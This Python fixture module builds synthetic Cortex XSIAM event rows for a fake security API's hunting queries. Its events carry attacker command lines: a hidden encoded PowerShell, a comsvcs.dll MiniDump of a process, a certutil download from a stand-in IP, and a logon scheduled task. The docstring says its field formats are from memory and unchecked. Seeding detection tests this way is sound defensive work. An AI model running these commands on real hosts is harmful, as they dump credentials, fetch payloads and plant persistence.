"""Synthetic rows of Cortex XSIAM's `xdr_data`, for the fake security API's XQL endpoints (assistant authoring
increment 7.6.4).

Ten events over the event types the XSOAR module's built-in queries use, on the hosts of the synthetic alerts in
xsiam_data.py, dated back from a clock that stands still at NOW (the Defender tables' clock), since a query's
`relativeTime` is counted back from the tenant's now. Field names are from the synthetic catalog
(app/hunting/xql_catalog.py); `_time` is in milliseconds. Unchecked against a tenant: what XSIAM returns for each field
(an enum as text, a time as milliseconds) is from memory. Every row has every field, null where it doesn't apply.
"""

from datetime import timedelta
from typing import Any

from stand_ins.defender_data import NOW

FIELDS = ("_time", "event_type", "agent_hostname", "agent_id", "actor_effective_username",
          "action_process_image_name", "action_process_image_command_line", "action_file_path",
          "action_file_sha256", "action_remote_ip", "action_remote_port", "action_evtlog_event_id", "dns_query_name")

# hours before NOW, event type, host, user, then the fields of that event type
_EVENTS: list[tuple[float, str, str, str, dict[str, Any]]] = [
    (1, "PROCESS", "ws-fin-07", "corp\\avery", {
        "action_process_image_name": "powershell.exe",
        "action_process_image_command_line": "powershell.exe -nop -w hidden -enc SQBFAFgA"}),
    (2, "NETWORK", "ws-fin-07", "corp\\avery", {"action_remote_ip": "203.0.113.50", "action_remote_port": 4444}),
    (3, "PROCESS", "ws-fin-07", "corp\\avery", {
        "action_process_image_name": "rundll32.exe",
        "action_process_image_command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full"}),
    (5, "EVENT_LOG", "srv-app-02", "NT AUTHORITY\\SYSTEM", {"action_evtlog_event_id": 4625}),
    (8, "FILE", "ws-hr-11", "corp\\jordan", {
        "action_file_path": "C:\\Users\\jordan\\AppData\\Roaming\\update.exe",
        "action_file_sha256": "9f2c4e1b7a3d5f6e8c0b2a4d6f8e0c1b3a5d7f9e1c3b5a7d9f1e3c5b7a9d1f3e"}),
    (12, "STORY", "ws-hr-11", "corp\\jordan", {"dns_query_name": "update-check.example.net"}),  # as the module's DNS query
    (20, "PROCESS", "srv-app-02", "corp\\svc-backup", {
        "action_process_image_name": "certutil.exe",
        "action_process_image_command_line": "certutil.exe -urlcache -f http://198.51.100.7/a.txt a.txt"}),
    (30, "EVENT_LOG", "srv-app-02", "NT AUTHORITY\\SYSTEM", {"action_evtlog_event_id": 4624}),
    (50, "NETWORK", "srv-app-02", "corp\\svc-backup", {"action_remote_ip": "198.51.100.7", "action_remote_port": 80}),
    (100, "PROCESS", "ws-hr-11", "corp\\jordan", {
        "action_process_image_name": "schtasks.exe",
        "action_process_image_command_line": "schtasks /create /tn upd /tr C:\\Users\\Public\\u.exe /sc onlogon"}),
]
_AGENTS = {"ws-fin-07": "a1f0c2d4", "srv-app-02": "b2e1d3c5", "ws-hr-11": "c3d2e4f6"}


def rows() -> list[dict[str, Any]]:
    """Every synthetic event, newest first."""
    out = []
    for hours, event_type, host, user, fields in _EVENTS:
        row = dict.fromkeys(FIELDS)
        row.update(_time=int((NOW - timedelta(hours=hours)).timestamp() * 1000), event_type=event_type,
                   agent_hostname=host, agent_id=_AGENTS[host], actor_effective_username=user, **fields)
        out.append(row)
    return out
